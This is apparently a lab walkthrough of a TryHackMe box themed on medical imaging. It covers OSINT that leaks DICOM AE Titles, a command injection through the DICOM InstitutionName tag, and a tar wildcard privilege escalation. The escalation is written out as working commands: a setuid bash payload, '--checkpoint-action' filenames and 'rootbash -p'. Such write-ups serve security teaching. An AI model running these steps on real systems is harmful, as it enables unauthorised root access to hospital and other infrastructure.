# Cypher Creek Clinic: OSINT, a DICOM Injection, and a Tar Wildcard to Root

*A walkthrough of a TryHackMe lab centered on medical imaging infrastructure — from a blackmail conversation found through OSINT to full root access.*

### Overview

Cypher Creek Clinic is built around DICOM (Digital Imaging and Communications in Medicine) — the standard protocol medical devices use to exchange imaging data like X-rays and CT scans. It's attack surface that rarely shows up in typical security training, which makes this box worth documenting in detail. The objective: identify the attacker, get a user shell, then root.

```
Recon → OSINT (identify attacker + leaked AE Titles) → DICOM command injection → user shell → tar wildcard privesc → root
```

### Recon

| Port | Service | Notes |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1, key-only — password auth disabled |
| 8080 | HTTP | Gunicorn, "The CypherCreek Cyberspace" |
| 11112 | DICOM | DCMTK storescp — the real attack surface |

SSH was a dead end immediately (key-only auth, no password fallback). Port 11112 running DICOM was the standout — it's not a service most engagements or labs touch, which made it the obvious area to dig into.

### Step 1 — The web application

The site on port 8080 turned out to be a social-media-style platform with a few named sections:

- `/peakbook/` — a login-gated section
- `/trekkie/` — a public profile page for a user, `RidgeRunner_84`
- A handful of other pages (`/towncryer`, `/gazette`) that were mostly flavor text, no functional surface

Credentials for PeakBook were found elsewhere (see Step 2) — logging in gave access as **Ben Dit** (uid 14), described as an independent contractor.

### Step 2 — OSINT: identifying the attacker and leaking DICOM credentials

Once inside PeakBook, a conversation thread between **Ben Dit** and **Dr. Will Wellby** told the actual story of the box: Ben Dit was blackmailing Dr. Wellby. As part of the exchange, Ben sent a photo of the X-ray console's configuration screen — intended as proof of access, but it also happened to capture the exact DICOM AE Titles the service uses.

**Why AE Titles matter:** DICOM associations require the Called AE Title (the receiving service — here, the clinic's PACS) and the Calling AE Title (the initiating device — here, the X-ray machine) to match exactly before a connection is accepted. Functionally, these are a weak form of credential. Leaking them through a casual screenshot is equivalent to leaking a username/password pair — just in a protocol most people don't think to protect the same way.

The photo yielded:

- Called AE Title (clinic/PACS): `[REDACTED]`
- Calling AE Title (X-ray machine): `[REDACTED]`

This is also a clean example of why OSINT matters even in infrastructure-heavy engagements: the DICOM service itself gave away nothing without these values, and no amount of protocol-level enumeration would have produced them — they only existed in a conversation on an entirely separate part of the application.

### Step 3 — DICOM exploitation to a user shell

With AE Titles in hand, the first step was confirming an association was even possible:

```
echoscu -v 10.112.130.13 11112 -aet [CALLING_AE] -aec [CALLED_AE]
→ Association Accepted
```

With the handshake confirmed, a malicious DICOM file was constructed that injected a shell command into the `InstitutionName` metadata tag, `(0008,0080)` — one of many free-text fields DICOM files carry. The file was sent to the service:

```
storescu -aec [CALLED_AE] -aet [CALLING_AE] 10.112.130.13 11112 payload.dcm
```

The backend (an Orthanc/storescp-based PACS implementation) processed the `InstitutionName` field insecurely, passing its content into a shell context rather than treating it as inert metadata. This returned a reverse shell as the service account, `orthanc`. User flag captured.

**Root cause:** classic injection via a metadata field that was never meant to be treated as executable — a pattern worth generalizing beyond DICOM specifically. Any system that ingests structured metadata (EXIF tags, document properties, file headers) is a potential injection point if any downstream process ever interpolates that field into a command, log line, or filename without sanitization.

### Step 4 — Privilege escalation via a root cron job and a tar wildcard

Enumeration as `orthanc` turned up a cron job:

```
# /etc/cron.d/orthanc-backup
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh
```

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

Three things made this exploitable:
1. The job runs as **root**, every 5 minutes.
2. The `tar` command uses a bare `*` wildcard.
3. `orthanc` has write access to the directory the wildcard expands inside.

When a shell expands `*` inside a directory, any filename present becomes a literal argument to the command being run — including filenames crafted to look like command-line flags. `tar` has a documented feature (`--checkpoint` / `--checkpoint-action`) that's exploitable exactly this way:

```bash
cd /var/lib/orthanc/archive

cat > shell.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x shell.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

| Step | Purpose | Why it works |
|---|---|---|
| `shell.sh` | The payload that will run as root | Copies `/bin/bash` and sets its setuid bit |
| `touch -- '--checkpoint=1'` | Creates a file that becomes a `tar` flag once `*` expands | Tells `tar` to trigger a checkpoint action after 1 file processed |
| `touch -- '--checkpoint-action=exec=sh shell.sh'` | A second flag-shaped filename | Tells `tar`, on reaching the checkpoint, to execute `sh shell.sh` — as whatever user is running `tar`, which here is root |

Waiting for the next scheduled cron run (up to 5 minutes), then:

```
/tmp/rootbash -p
```

The `-p` flag stops bash from dropping the inherited setuid privileges on startup, preserving root. Root flag captured.

**Root cause:** a root-owned scheduled task operating on a wildcard inside a directory writable by a lower-privileged account. This is a well-documented class of Linux privilege escalation (wildcard injection against `tar`, `rsync`, `chown`, and similar tools), but it remains common because it looks completely unremarkable in a code review — `tar czf backup.tgz *` reads as an ordinary backup command until you ask who can write to the directory it's pointed at.

### The full chain

| Step | Finding | Access gained |
|---|---|---|
| 1 | OSINT via a blackmail conversation on an in-app social platform | Leaked DICOM AE Titles |
| 2 | Command injection via DICOM `InstitutionName` metadata tag | User shell (`orthanc`) |
| 3 | Wildcard injection against a root cron `tar` job | Root shell |

### Takeaways

- **Protocol-specific attack surface is under-tested, not safe.** DICOM barely appears in general security training, but it has the same categories of risk as any other service that parses structured input — injection, weak authentication-equivalent values, insecure defaults.
- **OSINT doesn't stop at usernames and emails.** A screenshot shared for an entirely unrelated reason (here, blackmail "proof") leaked protocol credentials that no amount of direct enumeration against the DICOM service would have produced.
- **Any field that reaches a shell is an injection point — including metadata.** `InstitutionName` is meant to be descriptive text. The vulnerability wasn't the field; it was a backend that never drew a line between "data" and "something that gets executed."
- **Wildcard expansion against privileged, scheduled commands is still a live technique.** It's old, it's documented, and it still works anywhere a root job touches a directory a lower-privileged user can write to.

### Final note

What made this box worth a full write-up rather than a quick note is how little of the chain depended on any single "hard" exploit. The hardest part, technically, was constructing the malicious DICOM file — everything else was reading a conversation, confirming a well-known cron wildcard pattern, and following through. That's a fairly accurate picture of a lot of real-world findings: the technique is rarely the hard part. Noticing where to apply it is.
